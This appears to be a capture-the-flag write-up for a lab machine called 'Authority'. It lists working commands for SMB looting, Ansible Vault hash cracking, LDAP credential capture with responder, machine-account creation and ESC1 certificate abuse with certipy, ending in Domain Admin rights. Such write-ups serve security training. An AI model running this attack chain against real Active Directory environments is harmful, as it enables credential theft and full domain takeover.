---
publish: true
title: Authority
created: 2026-12-19T22:57:56.279Z
modified: 2026-12-31T05:15:55.382Z
---

![](<attachments/Pasted image 20261231001157.png>)

Initial Nmap Scan:
```
sudo nmap -sC -sV -Pn -oA nmap_scan 10.129.229.56
```

Nmap result:
```
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: IIS Windows Server
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-20 03:03:04Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-20T03:03:54+00:00; +3h59m59s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Not valid before: 2022-08-09T23:03:21
|_Not valid after:  2024-08-09T23:13:21
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-20T03:03:54+00:00; +3h59m59s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Not valid before: 2022-08-09T23:03:21
|_Not valid after:  2024-08-09T23:13:21
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-20T03:03:54+00:00; +3h59m59s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Not valid before: 2022-08-09T23:03:21
|_Not valid after:  2024-08-09T23:13:21
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-20T03:03:54+00:00; +3h59m59s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Not valid before: 2022-08-09T23:03:21
|_Not valid after:  2024-08-09T23:13:21
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
8443/tcp open  ssl/http      Apache Tomcat (language: en)
|_http-title: Site doesn't have a title (text/html;charset=ISO-8859-1).
| ssl-cert: Subject: commonName=172.16.2.118
| Not valid before: 2026-12-18T02:54:44
|_Not valid after:  2028-12-19T14:33:08
|_ssl-date: TLS randomness does not represent time
| tls-alpn: 
|_  h2
Service Info: Host: AUTHORITY; OS: Windows; CPE: cpe:/o:microsoft:windows

```

A lot of interesting services here. I'll start with some anonymous authentication to SMB, which is usually the first thing I like to look at.

```
nxc smb 10.129.229.56 -u 'anonymous' -p '' --shares
```

It appears anonymous access is allowed. This allowed us to retrieve information of two non-default folders. One of which we have read access to:
![](<attachments/Pasted image 20261219185011.png>)

I ran the following command to recursively download the content of the share:
```
smbclient //10.129.229.56/Development -N -c "recurse ON; prompt OFF; mget *"
```

Searching through any information on these files, we come across an xml file at "Automation/Ansible/PWM/templates/tomcat-users.xml.j2" with two credential pairs.

![](<attachments/Pasted image 20261219185754.png>)

There was another file as well containing hashes

![](<attachments/Pasted image 20261219193955.png>)

another file named "ansible_inventory" contained a credential pair:
![](<attachments/Pasted image 20261219194327.png>)

We found a couple more credentials (In the ADCS folder, and more) but they lead to dead ends, though, I added them to our password list for future reference. We will focus on the ANSIBLE_VAULT hashes we retrieved in the above screenshot.

We start by making a file for each without any spaces, as so (For all 3, independently):
![](<attachments/Pasted image 20261220165452.png>)

Then, for each hash, we use ansible2john to give us something to crack:

```bash
ansible2john pwm_admin_password pwm_admin_login ldap_admin_password
```

Which is successful:
![](<attachments/Pasted image 20261220165622.png>)

We output these hashes to a file:
```
ansible2john pwm_admin_password pwm_admin_login ldap_admin_password > ansible.hashes
```

then run john against it with a wordlist:
```
john ansible.hashes --wordlist=rockyou.txt
```

Which it appears that the hashes were successfully cracked:
![](<attachments/Pasted image 20261220170037.png>)

We use this password to decrypt the Ansible Vault data (The pre-ansible2john hashes)
```
cat pwm_admin_password | ansible-vault decrypt
```
(repeat for the other files you made of the hashes, specifically with no spaces/indents)

![](<attachments/Pasted image 20261220171454.png>)

Since the decryption was successful, I was digging around with nxc attempting to authenticate without any luck. It appears though that the pwn_admin_password will get us into the Configuration Manager part of the webpage: 

![](<attachments/Pasted image 20261220184625.png>)

![](<attachments/Pasted image 20261220184427.png>) 

Also giving us access to the editor as well:

![](<attachments/Pasted image 20261220185500.png>)

We notice in the above screenshot there is a section for Testing an LDAP profile. We could also re-direct the LDAP URL as well and form an attack this way. 

I added an LDAP URL (plain LDAP) to my attack host: 
![](<attachments/Pasted image 20261220191144.png>)

I prepared my attack host with responder to intercept the query:
```
sudo responder -I tun0 -dwv
```

Which gets us the svc_ldap credentials:
![](<attachments/Pasted image 20261220191244.png>)

From our port scan earlier, I see winrm is a quick way to grab the user flag:
```
evil-winrm -i 10.129.229.56 -u 'svc_ldap' -p 'lDaP_<SNIP>'
```
![](<attachments/Pasted image 20261220191559.png>)

Enumerating the host, I notice an interesting group I am apart of:
![](<attachments/Pasted image 20261221185210.png>)

This is almost certainly a CA server. I run certipy-ad to find any vulnerable templates here:
```
certipy-ad find -u 'svc_ldap' -p 'lDaP_<SNIP>' -dc-ip 10.129.229.56 -vulnerable -enabled -stdout
```

This gives us the information that ESC1 is available to abuse. 
![](<attachments/Pasted image 20261221185822.png>)

Running the typical ESC1 escalation gives me no luck here:
```
certipy-ad req -u 'svc_ldap' -p 'lDaP_<SNIP>' -dc-ip 10.129.229.56 -target 'authority.authority.htb' -ca 'AUTHORITY-CA' -template 'CorpVPN' -upn 'admininstrator@authority.htb'
```

```
[-] Got error while requesting certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
```

Digging through the certipy output more, I noticed that we'll have to abuse this with an actual machine account since we are obviously not Enterprise or Domain Admins just yet, which are the only other groups that have rights to it.
![](<attachments/Pasted image 20261221190927.png>)

So I test if we can just create one ourselves

```
impacket-addcomputer authority.htb/svc_ldap:'lDaP_<SNIP>' -computer-name 'pwn$' -computer-pass 'Pwn123!' -dc-ip 10.129.229.56
```

Now we will attempt the same certipy escalation tactic with this new account instead:
```
certipy-ad req -u 'pwn$' -p 'Pwn123!' -dc-ip 10.129.229.56 -target 'authority.authority.htb' -ca 'AUTHORITY-CA' -template 'CorpVPN' -upn 'administrator@authority.htb'
```

![](<attachments/Pasted image 20261221191336.png>)

Success!

```
certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.229.56 -ldap-shell
```

This gets us the LDAP shell:
![](<attachments/Pasted image 20261221191852.png>)

Which then we add the svc_ldap account to the Domain Admins group here:
```
add_user_to_group svc_ldap "Domain Admins"
```

This allows us to head back over to our WinRM session (Re-authenticating just in case the permissions didn't update yet) and grab the root flag!
![](<attachments/Pasted image 20261221192106.png>)